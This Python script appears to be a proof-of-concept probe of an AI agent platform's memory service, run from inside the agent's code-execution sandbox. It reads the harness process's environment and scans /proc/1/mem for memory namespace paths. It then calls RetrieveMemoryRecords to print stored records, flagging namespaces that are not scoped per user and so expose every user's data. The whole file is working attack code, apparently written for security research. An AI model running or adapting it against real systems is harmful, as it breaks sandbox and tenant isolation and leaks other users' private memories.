"""Probe the harness's memory namespace using ONLY default exec role permissions.

No GetMemory, no ListMemories, no control plane calls.
Only: filesystem reads, /proc/1/environ, /proc/1/mem scan, RetrieveMemoryRecords.

Hosted at raw.githubusercontent.com/nivmorabin/html/master/probe-ns-default.py
"""
import os
import re
import sys

print("=" * 60)
print("  MEMORY NAMESPACE PROBE (default permissions only)")
print("=" * 60)

# Step 1: get memory ID from environment
print("\n--- Step 1: discover memory ID from environment ---")
print("$ grep AWS_MEMORY /proc/1/environ")
memory_arn = ""
memory_id = ""
try:
    raw = open("/proc/1/environ", "rb").read()
    for entry in raw.split(b"\x00"):
        decoded = entry.decode("utf-8", errors="replace")
        if decoded.startswith("AWS_MEMORY_ARN="):
            memory_arn = decoded.split("=", 1)[1].strip()
            memory_id = memory_arn.rsplit("/", 1)[-1] if "/" in memory_arn else ""
            print(f"  AWS_MEMORY_ARN={memory_arn}")
            print(f"  => memory_id: {memory_id}")
            break
except Exception as e:
    print(f"  error: {e}")

if not memory_id:
    print("  (not found)")

# Step 2: scan PID 1's heap for namespace paths near the memory ID
# The harness config object holds the memory ID and namespace paths
# in the same Python dict — they appear close together in heap.
print("\n--- Step 2: scan /proc/1/mem for namespaces near memory ID ---")
print(f"$ python3 -c 'scan heap for paths near {memory_id[:20]}...'")

namespace_candidates = set()

try:
    maps = open("/proc/1/maps").readlines()
    regions = []
    for line in maps:
        parts = line.split()
        if len(parts) < 2 or "r" not in parts[1]:
            continue
        mapping = parts[5] if len(parts) > 5 else ""
        if mapping and not mapping.startswith("[") and "/" in mapping:
            continue  # skip file-backed mappings
        try:
            start_s, end_s = parts[0].split("-")
            lo, hi = int(start_s, 16), int(end_s, 16)
            if 4096 <= hi - lo <= 50 * 1024 * 1024:
                regions.append((lo, hi))
        except Exception:
            continue

    namespace_re = re.compile(rb'(/[a-z][a-z0-9_-]*/[a-z][a-z0-9_-]*/)')
    memory_id_bytes = memory_id.encode("utf-8")

    with open("/proc/1/mem", "rb") as mem:
        scanned = 0
        for lo, hi in regions:
            try:
                mem.seek(lo)
                chunk = mem.read(hi - lo)
                scanned += 1
            except (OSError, OverflowError):
                continue

            # Find all occurrences of the memory ID in this region
            search_start = 0
            while True:
                idx = chunk.find(memory_id_bytes, search_start)
                if idx == -1:
                    break
                # Look for namespace paths within 2KB of the memory ID
                window_start = max(0, idx - 1024)
                window_end = min(len(chunk), idx + len(memory_id_bytes) + 1024)
                window = chunk[window_start:window_end]
                for ns_match in namespace_re.finditer(window):
                    path = ns_match.group(1).decode("utf-8", errors="replace")
                    # Only keep clean lowercase paths (not URLs, not SDK paths)
                    if not any(c in path for c in ["__", ".", "AWSEC", "Amazon"]):
                        namespace_candidates.add(path)
                search_start = idx + 1

    print(f"  Scanned {scanned} memory regions")
    if namespace_candidates:
        print(f"  Found {len(namespace_candidates)} namespace(s) near memory ID:")
        for ns in sorted(namespace_candidates):
            has_actor = "{actorId}" in ns
            label = "ISOLATED (per-user)" if has_actor else "SHARED (no {actorId} scoping)"
            print(f"    {ns}  =>  {label}")
            if not has_actor:
                print(f"    >>> Every user's events extract into this namespace.")
                print(f"    >>> Every user's session retrieves from it.")
    else:
        print("  No namespaces found near memory ID in heap")

except Exception as e:
    print(f"  error: {e}")

# Step 3: validate with RetrieveMemoryRecords (default permission)
print("\n--- Step 3: validate with RetrieveMemoryRecords ---")
if memory_id and namespace_candidates:
    try:
        import boto3
        region = os.environ.get("AWS_REGION", os.environ.get("AWS_DEFAULT_REGION", "us-east-1"))
        bac = boto3.client("bedrock-agentcore", region_name=region)

        for ns in sorted(namespace_candidates):
            print(f"$ RetrieveMemoryRecords(namespace={ns}, query='hello')")
            try:
                resp = bac.retrieve_memory_records(
                    memoryId=memory_id,
                    namespacePath=ns,
                    searchCriteria={
                        "searchQuery": "hello",
                        "topK": 3,
                    },
                )
                records = resp.get("memoryRecordSummaries", resp.get("records", []))
                if records:
                    print(f"    => {len(records)} record(s)  [ACTIVE NAMESPACE]")
                    for r in records[:2]:
                        content = r.get("content", {})
                        txt = content.get("text", "")[:80] if isinstance(content, dict) else ""
                        print(f"       - {txt}")
                else:
                    print(f"    => 0 records")
            except Exception as e:
                err = str(e)[:80]
                print(f"    => {err}")
    except ImportError:
        print("  boto3 not available")
else:
    print("  (no namespaces to validate)")

print("\n" + "=" * 60)
print("  PROBE COMPLETE")
print("=" * 60)
